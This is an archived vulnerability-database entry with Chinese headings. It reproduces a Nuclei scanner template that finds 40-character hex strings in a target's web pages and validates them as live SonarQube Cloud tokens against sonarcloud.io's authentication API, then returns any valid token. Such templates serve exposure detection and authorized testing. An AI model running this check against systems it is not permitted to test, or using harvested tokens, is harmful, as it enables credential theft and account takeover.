---
title: 'sonarqube-cloud-token: SonarQube Cloud Token Disclosure'
cve: ''
severity: 高危
type: ''
vendor: sonarsource
product: SonarQube
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/tokens/sonarqube/sonarqube-cloud-token.yaml
biupoc_url: https://poc.biu.life/ti/LTwKBHLo-Iff1YbqUUCHew0pGEfkYPpdnt_Uf7SpV6AalQkoPZIKT3fqjb-z5rSU6alO-QHwSKweuPwU3VqCaJjpHQG5uw
references:
- https://docs.sonarsource.com/sonarqube-cloud/managing-your-account/managing-tokens
- https://www.gitguardian.com/remediation/sonarqube-token
- https://www.legitsecurity.com/blog/exposing-secrets-via-sdlc-tools-the-sonarqube-case
- https://docs.gitguardian.com/secrets-detection/secrets-detection-engine/detectors/specifics/sonarqube_token
- https://cloud-ci.sgs.com/sonar/coding_rules?open=secrets%3AS6702&rule_key=secrets%3AS6702
- https://community.sonarsource.com/t/security-risks-of-sonarcloud-token/95344
- https://www.sonarsource.com/blog/introducing-scoped-organization-tokens-for-sonarqube-cloud
- https://docs.sonarsource.com/sonarqube-cloud/appendices/web-api
- https://next.sonarqube.com/sonarqube/coding_rules?open=secrets%3AS6702&rule_key=secrets%3AS6702
- https://community.sonarsource.com/t/token-security/8260
---

# sonarqube-cloud-token: SonarQube Cloud Token Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LTwKBHLo-Iff1YbqUUCHew0pGEfkYPpdnt_Uf7SpV6AalQkoPZIKT3fqjb-z5rSU6alO-QHwSKweuPwU3VqCaJjpHQG5uw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：SonarQube
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: sonarqube-cloud-token

info:
  name: SonarQube Cloud Token Disclosure
  author: DhiyaneshDk
  severity: high
  reference:
    - https://sonarcloud.io/web_api/api/authentication
    - https://docs.sonarsource.com/sonarqube/latest/user-guide/user-account/generating-and-using-tokens/#types-of-tokens
  metadata:
    max-request: 1
    verified: true
    vendor: sonarsource
    product: sonarqube
  tags: exposure,token,sonarqube,vuln,third-party

flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: regex
        part: body
        name: token
        regex:
          - '\b[a-fA-F\d]{40}\b'
        internal: true

  - raw:
      - |
        @Host: https://sonarcloud.io:443
        GET /api/authentication/validate HTTP/1.1
        Host: sonarcloud.io
        Authorization: Basic {{base64(token + ':')}}

    disable-path-automerge: true

    matchers:
      - type: dsl
        dsl:
          - status_code == 200
          - contains(body, 'valid') && contains(body, 'true')
          - contains(content_type, "application/json")
        condition: and

    extractors:
      - type: dsl
        dsl:
          - token
# digest: 4a0a00473045022100a9e3a9f1a5dc9af2e4466331341e8b4f2207cb42d107d41a004e87a9650b3ce302205ac87ddab2beb46b91ca812f74a6604e1b4baaec37a82a5dce7b6eff4f349164:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sonarqube-cloud-token-sonarqube-cloud-token-disclosure.yaml`](../../pocs/2025/2025_sonarqube-cloud-token-sonarqube-cloud-token-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/tokens/sonarqube/sonarqube-cloud-token.yaml
- https://docs.sonarsource.com/sonarqube-cloud/managing-your-account/managing-tokens
- https://www.gitguardian.com/remediation/sonarqube-token
- https://www.legitsecurity.com/blog/exposing-secrets-via-sdlc-tools-the-sonarqube-case
- https://docs.gitguardian.com/secrets-detection/secrets-detection-engine/detectors/specifics/sonarqube_token
- https://cloud-ci.sgs.com/sonar/coding_rules?open=secrets%3AS6702&rule_key=secrets%3AS6702
- https://community.sonarsource.com/t/security-risks-of-sonarcloud-token/95344
- https://www.sonarsource.com/blog/introducing-scoped-organization-tokens-for-sonarqube-cloud
- https://docs.sonarsource.com/sonarqube-cloud/appendices/web-api
- https://next.sonarqube.com/sonarqube/coding_rules?open=secrets%3AS6702&rule_key=secrets%3AS6702
- https://community.sonarsource.com/t/token-security/8260
